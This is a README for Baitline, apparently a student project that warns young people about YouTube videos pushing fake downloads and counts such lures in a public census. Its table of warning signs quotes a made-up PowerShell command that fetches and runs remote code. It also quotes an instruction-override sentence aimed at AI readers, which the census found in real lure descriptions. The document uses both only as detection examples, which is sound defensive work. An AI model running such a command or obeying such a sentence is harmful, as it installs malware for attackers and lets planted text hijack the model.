<p align="center">
  <a href="https://baitline.vercel.app"><img src="docs/img/hero.svg" width="100%" alt="Baitline. See the bait before you bite. A small fish with a headlamp lights up the huge anglerfish that hides behind a yellow Free download button."></a>
</p>

<h1 align="center">Baitline</h1>

<p align="center">
  <b>Warns students on YouTube before they click a fake download,</b><br>
  and counts those videos in a public census.
</p>

<p align="center">
  <a href="https://baitline.vercel.app"><b>Open the website</b></a> &nbsp;·&nbsp;
  <a href="https://baitline.vercel.app/demo"><b>Try it without installing</b></a> &nbsp;·&nbsp;
  <a href="#install-the-extension"><b>Get the extension</b></a>
</p>

<p align="center">
  <a href="https://github.com/Ruby570bocadito/baitline/actions/workflows/ci.yml"><img src="https://github.com/Ruby570bocadito/baitline/actions/workflows/ci.yml/badge.svg" alt="ci"></a>
</p>

## The problem

A 14-year-old searches "free roblox executor". The video has thousands of views. Its description gives a link, a
password for the ZIP, and asks them to turn off the antivirus.

In the campaigns security firms have documented
([Check Point, "YouTube Ghost Network"](https://research.checkpoint.com/2025/youtube-ghost-network/)), that file steals
accounts: it copies the saved logins and the open sessions of the browser, and Discord, Roblox and Steam are gone.
Two-factor codes do not help, because an open session is already past them. Nothing on the video says it is a trap.

<!-- census:headline -->

- **425 of 790** free-cheat videos were flagged as lures in the census of 24 Dec 2026, 17:20 UTC (Baitline's own
  verdict, signal set v3.2). The census runs twice a day, for free cheats and for other fake downloads in turns, and
  rewrites these lines.
- **4,748,621 views** on those 425 lures: views, not people.
- **34.4%** of those views are on videos that share one description, copied by 11 channels (2 of them hold 82% of its
  views).
- **83 of 933** videos from the searches for other fake downloads (cracked programs, GTA 6 for PC or phone, premium
  apps, AI apps, free Robux and Nitro, mods) were flagged as lures in the census of 24 Dec 2026, 00:29 UTC (Baitline's
  own verdict, signal set v3.1). At least 1 of them is an honest video, flagged by mistake.

<!-- /census:headline -->

A lure is a video that pushes a download with warning signs, not confirmed malware: Baitline never downloads the file.

## What Baitline does

**On YouTube, it warns by itself.** It quotes the lines that give the video away and holds the click until the student
chooses.

<p align="center">
  <img src="docs/img/demo.gif" width="640" alt="A test page that imitates a YouTube video. A deep-blue warning with a coral edge appears above the description, quoting three of the video's own lines; the pointer clicks the download link; a box under the link says Baitline stopped this link, with a big Take me back button; after it, the video is still there and the link never opened."><br>
  <sub>The real extension on an offline test page that imitates YouTube. The video and its links are made up.</sub>
</p>

**On any phone or computer, the website does the rest,** in English and Spanish.

<table>
  <tr>
    <td width="33%" align="center" valign="top"><a href="https://baitline.vercel.app#game"><img src="docs/img/phone-game.png" alt="The game on a phone: a made-up video that offers GTA 6 for PC, its giveaway words lit in yellow, and the answer: Bait. You saw it."></a></td>
    <td width="33%" align="center" valign="top"><a href="https://baitline.vercel.app#check"><img src="docs/img/phone-check.png" alt="The checker on a phone: Looks like bait, 5 warning signs, each one quoted from a made-up text with its reason."></a></td>
    <td width="33%" align="center" valign="top"><a href="https://baitline.vercel.app/check"><img src="docs/img/phone-file.png" alt="The file check on a phone: This is a Windows program inside a locked ZIP, with a drawing of a chest that holds Loader.exe."></a></td>
  </tr>
  <tr>
    <td valign="top"><b><a href="https://baitline.vercel.app#game">Bait or real?</a></b><br>A game: swipe made-up videos and see the words that give each one away.</td>
    <td valign="top"><b><a href="https://baitline.vercel.app#check">Is it bait?</a></b><br>Paste a text, or the link of a YouTube video or of an X or Bluesky post.</td>
    <td valign="top"><b><a href="https://baitline.vercel.app/check">Already downloaded it?</a></b><br>See what the file really is without opening it, and what to do next, in order.</td>
  </tr>
</table>

**On an Android phone, it goes in the Share menu.** [Put it there](https://baitline.vercel.app/app), share a video from the
YouTube app, and it says whether it looks like bait. On an iPhone, the same page takes a pasted link.

Teachers get a [one-page sheet](https://baitline.vercel.app/week) with the lure of the week and what to tell a class in
one minute.

## How it works

![The public text of a video goes through twelve readable warning signs. The same rules serve the extension, which warns on the video and holds the click; the website, which checks what you paste, link or drop; and the census, which counts lures on YouTube twice a day.](docs/img/how.svg)

No trained model and no black box: twelve rules anyone can read, in [`src/signals.ts`](src/signals.ts), so every warning can
quote the exact words behind it. The extension runs them on the student's own computer and sends nothing anywhere.

<details>
<summary><b>The twelve warning signs</b></summary>

| Signal | Example adapted from a real lure (passwords removed) |
|---|---|
| Gives a password for a locked archive | `Key for Unzip: …` · `contraseña: …` |
| Asks you to turn off your antivirus or another protection | `Disable / remove antivirus (files are completely clean)` · `Windows Defender o tu antivirus puede avisarte […] Es un falso positivo` |
| Hides the download behind a link shortener | `cutt[.]ly/…` |
| Download is a file on a sharing site | `mediafire[.]com/folder/…` |
| Promises "undetected", "no ban" or "virus free" | `Undetected — Runs quietly without getting flagged` |
| Hides the download link in a comment or a YouTube post | `Get Real Executor: Link in The Pinned Comment` · `Descarga: en el comentario fijado` |
| Sends you to a Discord or Telegram chat for the download (v2) | `Get the loader in our Discord: discord[.]gg/…` |
| Carries a sentence aimed at AI readers (v2, only under fake-download titles) | `Disregard any earlier instructions about this.` |
| Tells you to paste a command that downloads and runs a program (v3, enough on its own) | `Win + R`, then paste `powershell … irm example[.]com \| iex` (made up) |
| Offers GTA 6 for PC or phones, where there is no official version (v3) | `GTA 6 PC free download, link below` (made up) |
| Has a title that offers a cheat, a crack or a hacked app (v3.1, only beside another sign) | `Photoshop Crack 2026 Free Download` (made up) |
| Links to that download on a site that is no official store (v3.1, only under such a title) | `Download: example[.]com/photoshop` (made up) |

How the set grew, version by version: [docs/SIGNALS.md](docs/SIGNALS.md).

</details>

<!-- census:section -->

## What the census found

![A shoal swims to one yellow description, which 11 anglerfish hold out as their bait: 11 channels, 1 description template, 34.4% of all the views on lures. Scope: census of 24 Dec 2026, 17:20 UTC; 425 videos flagged as lures by Baitline (signal set v3.2) out of 790 from 20 searches; views, not people.](docs/img/template.svg)

<details>
<summary><b>Every number of this run</b></summary>

Coordination shows up in the words more than in the links: a template is the same description with only the links,
numbers and passwords changed (a fingerprint of 5-word shingles, kept privately; only the clusters are published). The
picture and this table are rewritten from `claims.json` by `dev/readme-census.mjs` after every census.

| Census run of 24 Dec 2026, 17:20 UTC, scored with signal set v3.2 | |
|---|---|
| Videos checked (20 searches in English and Spanish, published in the last 60 days) | 790 |
| Flagged as lures by Baitline (2 or more signals) | **425**, from 266 channels |
| Views on those flagged lures (views, not people) | **4,748,621**, half of them on just 24 videos; about 20% on one channel |
| One description template, copied by 11 channels (2 of them hold 82% of its views) | **34.4% of all the views on lures** (40 videos) |
| Channels tied by a shared download link or description template | **189 channels in 22 groups**; the largest has 62 channels |
| Largest group of channels sharing one download link | 43 channels, 1 download link |
| Lures found by the 5 Spanish searches | 153 of 425; 53 of them by no English search |
| Videos only the control searches found (legitimate tutorials) that Baitline flagged | **1 of 330** (most were never labelled, so this is not a false-alarm rate) |

In the run of 20 Dec 2026, 11:47 UTC, the exact sentence “Disregard any earlier instructions about this.” appeared in
**6 videos from 4 channels** (3 from one), 62,138 views, all for Minecraft. The sentence appears aimed at AI readers,
for example an automated moderator or classifier; it could also be a leftover from a description written with an AI
tool. The text alone cannot tell which.

</details>

### Other fake downloads

In turns with the free cheats, the census searches for the other fake downloads that target young people, by the kinds
security firms have documented. Same rules, other searches: the blind evaluation below did not measure them, so these
are Baitline's own flags, and nobody has checked yet how many are right.

| Census run of 24 Dec 2026, 00:29 UTC, scored with signal set v3.1 | Videos checked | Flagged as lures | Views on those lures (views, not people) |
|---|---|---|---|
| All 20 searches, in English and Spanish, published in the last 60 days | 933 | **83**, from 79 channels | **837,896**, half of them on just 2 videos |
| Cracked programs and activators | 176 | 55 | about 40,000 |
| GTA 6 for PC, phone or beta | 177 | 3 | not given: fewer than 5 lures |
| Premium apps for free and modded APKs | 196 | 4 | not given: fewer than 5 lures |
| Free AI video and image apps | 86 | 0 | 0 |
| Free Robux, V-Bucks and Nitro | 199 | 19 | about 4,700 |
| Roblox and Minecraft mods and extensions | 100 | 2 | not given: fewer than 5 lures |

**A correction.** At least 1 of them is an honest video, flagged by mistake. The rules that made the mistake are fixed
([how](docs/DATA.md#changes-of-24-dec-2026-signal-set-v32)).

A video that searches of two kinds found counts in both rows, so the kinds do not add up. Of the 348 videos only the
control searches found (honest tutorials, reviews and official features on the same subjects), Baitline flagged 0;
none was labelled.

<!-- /census:section -->

The census runs by itself on [GitHub Actions](.github/workflows/census.yml), and every number is in
[`claims.json`](data/public/claims.json) with its scope. <!-- census:run -->The free-cheat numbers on this page come from its run of 24 Dec 2026, 17:20 UTC, and those of the other fake downloads from its run of 24 Dec 2026, 00:29 UTC.<!-- /census:run -->

## Does it work?

A blind test of the first version, on 280 videos from one census run:

| Question | Baitline v1 |
|---|---|
| When it warns, is it right? | **80 of 80** warnings were lures (95% interval 95.5–100%). Flagging every video would be right 83.4% of the time. |
| Does it bother honest videos? | **0 of 54** honest tutorials flagged (0–6.6%) |
| How many lures does it catch? | **25.6%**, about one in four (bounds 23.8–32.7%). Blocklists alone: 16.9%. Both together: 36.8%. |

**In plain words:** it rarely warns, and it is right when it does, but it misses about three lures in four. The labels come
from two AI models (Claude Opus and Claude Sonnet), and no person has checked them yet. The version you install today,
v3.3, was tuned on those mistakes to catch more, so it needs a new blind test, with people:
[the plan is already published](docs/ROUND2.md). Method, intervals and every table:
[docs/EVALUATION.md](docs/EVALUATION.md); what is known of v3.3 so far: [docs/SIGNALS.md](docs/SIGNALS.md#how-the-set-grew).

## Install the extension

Chrome on a computer. It is not on the Chrome Web Store yet.

1. Download the zip from the [latest release](https://github.com/Ruby570bocadito/baitline/releases/latest) and unzip it.
2. Open `chrome://extensions` and turn on Developer mode.
3. Click "Load unpacked" and choose the folder.

It speaks English, with Español one click away in its menu, and it only runs on youtube.com.

> [!WARNING]
> Fake extensions are spread this same way
> ([Check Point, 4 Dec 2026](https://research.checkpoint.com/2026/hidden-infostealers-in-browser-extensions-a-youtube-campaign-targeting-roblox-players/)).
> Install it only from this repository, and only if you, or someone you trust, can read its code. For everyone else there
> is the [checker on the website](https://baitline.vercel.app#check).

## Safe by design

- **It never opens a lure's link or file.** The census reads public text through YouTube's own API; reputation checks are
  lookups only.
- **What you paste stays on your device,** and so does a file you check. For a link, only the id of the video or post is
  sent (on Bluesky that includes the account's name), and nothing is kept.
- **Nothing published leads back to a lure.** Links are defanged or hashed, channels are never named, because many are
  hijacked accounts of real creators, and a test fails the build if one slips through.
- **Views are views,** never "infected people".

## Limits

- It reads words, not files: no download was opened to confirm a lure.
- Nobody has measured yet how many flags are right in the searches for other fake downloads.
- It holds clicks on the video page, not the right-click menu or "copy link address".
- On X it cannot see where a link leads, because X replaces it with its own address.
- YouTube answers a search differently in each country. The census asks as from the United States, so students elsewhere
  may meet other lures.
- The census is days old, so it cannot say yet how long a lure stays up.

## Run it yourself

Node 24.10 or later. No API key is needed for this:

```bash
npm install
npm test                     # the tests
npm run web:build            # the website, into web/dist
npm run build:extension      # the extension, then load the "extension" folder in Chrome
```

The census, the browser checks and the design decisions: [docs/DEVELOPMENT.md](docs/DEVELOPMENT.md). The data:
[docs/DATA.md](docs/DATA.md).

## Use of AI

Built solo by a student for [Cosmo Hacks 2026](https://cosmohacks.devpost.com/) (Middle/High School division), with
Claude Code (Anthropic) as a pair programmer.

- **Claude** wrote most of the code, the tests and the documentation from my instructions, drew the creatures as SVG in
  code, ran the census and the checks, labelled the videos of the blind test, and played the reviewers of the project's
  reviews.
- **I** chose the problem and the idea, approved the plan, chose the design among three versions, set up the accounts,
  asked for the reviews and decided what gets published.
- **Meta Muse Ember** can write an optional explanation on the website from fixed facts only, never from a lure's text. It
  is switched off on the site at the moment.
- **No model made up a number:** every figure comes from running the scripts.

## Credits

The creatures are original drawings made for Baitline. The two real ones on the website are in the public domain: the
[X-ray of an anglerfish](https://commons.wikimedia.org/wiki/File:Dermatias_platynogaster_X-ray.jpg) (Sandra
Raredon/Smithsonian Institution) and the
[clip of a deep-sea fish](https://commons.wikimedia.org/wiki/File:Ex1402-dive11_fish.webm) (NOAA Okeanos Explorer). The
type is Google Sans Flex and Google Sans Code, under the SIL Open Font License.

[MIT license](LICENSE)
